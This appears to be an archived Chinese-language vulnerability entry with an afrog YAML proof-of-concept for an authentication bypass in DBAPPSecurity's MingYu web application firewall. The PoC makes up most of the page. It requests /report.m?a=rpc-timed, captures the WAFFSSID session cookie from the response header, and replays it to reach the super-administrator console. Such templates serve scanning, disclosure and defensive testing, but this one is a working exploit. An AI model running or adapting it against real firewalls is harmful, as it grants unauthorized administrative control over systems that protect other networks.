---
title: 'dbappsecurity-mingyu-report-user-bypass: 明御 WEB 应用防火墙 bypass'
cve: ''
severity: 高危
type: ''
vendor: 安恒
product: 明御WEB应用防火墙
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dbappsecurity-mingyu-report-user-bypass.yaml
biupoc_url: https://poc.biu.life/ti/cDEq-A7CMTvn7O8U8O7T7a6kr9kVjzyFgLKfQoRN02hIaObujETKp2jGeEYAhfTMiQOMJc6OobY2JeMXNrPeYs4zr-DC2Mo4Dvla2pEIDJoV1lrpQLepoid8un-fYSYM
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%AE%89%E6%81%92-%E6%98%8E%E5%BE%A1WEB%E5%BA%94%E7%94%A8%E9%98%B2%E7%81%AB%E5%A2%99-report.php-%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.md
- https://zone.ci/aliyun/ali_highrisk/303849.html
- https://www.ddpoc.com/DVB-2022-3786.html
- https://avd.aliyun.com/detail?id=AVD-2022-1418796
- https://cloud.baidu.com/article/5043572
- https://github.com/ibaiw/2023Hvv
---

# dbappsecurity-mingyu-report-user-bypass: 明御 WEB 应用防火墙 bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cDEq-A7CMTvn7O8U8O7T7a6kr9kVjzyFgLKfQoRN02hIaObujETKp2jGeEYAhfTMiQOMJc6OobY2JeMXNrPeYs4zr-DC2Mo4Dvla2pEIDJoV1lrpQLepoid8un-fYSYM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：明御WEB应用防火墙
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

安恒 明御WEB应用防火墙 report.php文件存在硬编码设置的Console用户登录，攻击者可以通过漏洞直接登录后台

## PoC

```yaml
id: dbappsecurity-mingyu-report-user-bypass

info:
  name: 明御 WEB 应用防火墙 bypass
  author: 123456
  severity: high
  description: |-
    安恒 明御WEB应用防火墙 report.php文件存在硬编码设置的Console用户登录，攻击者可以通过漏洞直接登录后台
  tags: dbappsecurity,mingyu,bypass
  created: 2023/09/05

rules:
  r0:
    request:
      method: GET
      path: /report.m?a=rpc-timed
    expression: response.status == 200 && response.body.bcontains(b'error_0x110005')
    output:
      search: '"Set-Cookie: WAFFSSID=(?P<waffssid>.*?);".bsubmatch(response.raw_header)'
      waffssid: search["waffssid"]
  r1:
    request:
      method: GET
      path: /
      headers:
        Cookie: "WAFFSSID={{waffssid}}"
    expression: response.status == 200 && response.body.bcontains(b'console') && response.body.bcontains(b'退出') && response.body.bcontains(b'超级管理员')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_dbappsecurity-mingyu-report-user-bypass-明御-web-应用防火墙-bypass.yaml`](../../pocs/2025/2025_dbappsecurity-mingyu-report-user-bypass-明御-web-应用防火墙-bypass.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dbappsecurity-mingyu-report-user-bypass.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%AE%89%E6%81%92-%E6%98%8E%E5%BE%A1WEB%E5%BA%94%E7%94%A8%E9%98%B2%E7%81%AB%E5%A2%99-report.php-%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E.md
- https://zone.ci/aliyun/ali_highrisk/303849.html
- https://www.ddpoc.com/DVB-2022-3786.html
- https://avd.aliyun.com/detail?id=AVD-2022-1418796
- https://cloud.baidu.com/article/5043572
- https://github.com/ibaiw/2023Hvv
